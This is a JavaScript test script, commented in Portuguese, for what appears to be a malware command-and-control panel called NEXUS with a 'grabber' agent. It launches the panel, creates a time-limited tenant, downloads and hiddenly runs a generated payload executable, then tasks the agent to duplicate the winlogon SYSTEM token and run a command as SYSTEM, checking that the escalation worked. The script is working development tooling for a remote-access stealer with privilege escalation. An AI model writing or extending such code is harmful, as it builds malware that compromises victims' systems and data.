// language: JavaScript (ESM), file: painel/tools/test-token-system.mjs
// Token de um processo SYSTEM (winlogon): o agente habilita SeDebug, abre o
// processo, duplica o token e executa — prova de "rodar como sistema".

import { spawn, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const HERE = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(HERE, '..');
const PORTA = 8880 + Math.floor(Math.random() * 9);
const TOKEN = 'ts' + Math.floor(Math.random() * 1e6);
const BASE = `http://127.0.0.1:${PORTA}`;
const DIR = fs.mkdtempSync(path.join(os.tmpdir(), '2p-ts-'));
const esperar = (ms) => new Promise((r) => setTimeout(r, ms));

let ok = 0;
let falhou = 0;
function check(nome, cond, detalhe = '') {
  if (cond) { ok += 1; console.log(`  ok   ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
  else { falhou += 1; console.log(`  FAIL ${nome}${detalhe ? '  (' + detalhe + ')' : ''}`); }
}

async function json(caminho, opcoes = {}) {
  const r = await fetch(BASE + caminho, opcoes);
  const t = await r.text();
  try { return { status: r.status, corpo: JSON.parse(t) }; } catch { return { status: r.status, corpo: t }; }
}

function pidDe(nome) {
  try {
    const saida = execFileSync('powershell', ['-NoProfile', '-Command',
      `(Get-Process -Name ${nome} -ErrorAction SilentlyContinue | Select-Object -First 1).Id`], { encoding: 'utf8' });
    return Number(saida.trim()) || 0;
  } catch { return 0; }
}

async function main() {
  for (const nome of ['base.exe', 'payload_key.h', 'payload.bin']) {
    const origem = path.join(ROOT, 'data', nome);
    if (fs.existsSync(origem)) fs.copyFileSync(origem, path.join(DIR, nome));
  }
  const painel = spawn(process.execPath, [path.join(ROOT, 'server.mjs')], {
    cwd: ROOT,
    env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', NEXUS_PORT: String(PORTA), NEXUS_DATA: DIR, NEXUS_TOKEN: TOKEN, NEXUS_PUBLIC_URL: BASE, NEXUS_SOCKS: '0' },
    stdio: 'ignore',
  });
  try {
    for (let i = 0; i < 60; i += 1) { await esperar(250); try { await fetch(BASE + '/api/status'); break; } catch { /* sobe */ } }
    const criado = await json('/api/admin/tenant?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ action: 'create', name: 'TokenSystem', days: 30 }),
    });
    const exe = path.join(DIR, 'alvo.exe');
    const dl = await fetch(BASE + '/x?token=' + criado.corpo.token);
    fs.writeFileSync(exe, Buffer.from(await dl.arrayBuffer()));
    const alvo = spawn(exe, [], {
      env: { ...process.env, NEXUS_LEGACY_C2: '1', NEXUS_REQUIRE_DESKTOP: '0', GRABBER_CHILD_MODE: 'agent', GRABBER_AGENT_NO_INSTALL: '1' },
      stdio: 'ignore', windowsHide: true,
    });
    let id = null;
    for (let i = 0; i < 60; i += 1) {
      await esperar(500);
      const lista = await json('/api/clients?token=' + TOKEN);
      if (lista.corpo && lista.corpo.clients && lista.corpo.clients.length) { id = lista.corpo.clients[0].id; break; }
    }
    check('agente registrou', Boolean(id));
    if (!id) return;

    const winlogon = pidDe('winlogon');
    check('winlogon encontrado', winlogon > 0, 'pid ' + winlogon);
    if (!winlogon) return;

    const marcador = path.join(os.tmpdir(), '2p-sys-marca.txt');
    fs.rmSync(marcador, { force: true });
    const cmd = await json('/api/client/command?token=' + TOKEN, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ client: id, type: 'token_run', payload: { pid: winlogon, command: `whoami > "${marcador}"` } }),
    });
    const rid = cmd.corpo && cmd.corpo.request_id;
    let resultado = null;
    for (let i = 0; i < 60 && rid; i += 1) {
      await esperar(500);
      const r = await json(`/api/client/result?id=${rid}&token=${TOKEN}`);
      if (r.corpo && r.corpo.pending === false) { resultado = r.corpo; break; }
    }
    check('token_run no processo SYSTEM', Boolean(resultado && resultado.ok), resultado ? JSON.stringify(resultado).slice(0, 120) : 'sem resposta');
    const conteudo = fs.existsSync(marcador) ? fs.readFileSync(marcador, 'utf8').trim().toLowerCase() : '';
    check('whoami rodou como SYSTEM', conteudo.includes('system') || conteudo.includes('sistema'), conteudo || 'sem arquivo');
    try { alvo.kill(); } catch { /* saiu */ }
  } finally {
    try { painel.kill(); } catch { /* morreu */ }
  }
}

try { await main(); } finally {
  try { fs.rmSync(DIR, { recursive: true, force: true }); } catch { /* preso */ }
}
console.log(`\n${ok} ok, ${falhou} falha(s)`);
process.exit(falhou ? 1 : 0);
